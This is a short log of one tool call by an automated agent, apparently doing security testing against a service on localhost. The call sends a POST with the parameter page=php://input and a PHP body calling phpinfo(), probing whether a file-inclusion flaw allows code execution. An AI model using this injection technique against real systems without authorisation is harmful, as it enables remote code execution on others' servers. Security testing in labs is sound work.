# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s; check if php://input triggers code execution","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"\u003c?php phpinfo(); ?\u003e","method":"POST","query-params":"page=php://input","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32811/index.php"},"identifier":"post_php_input_test"}
```

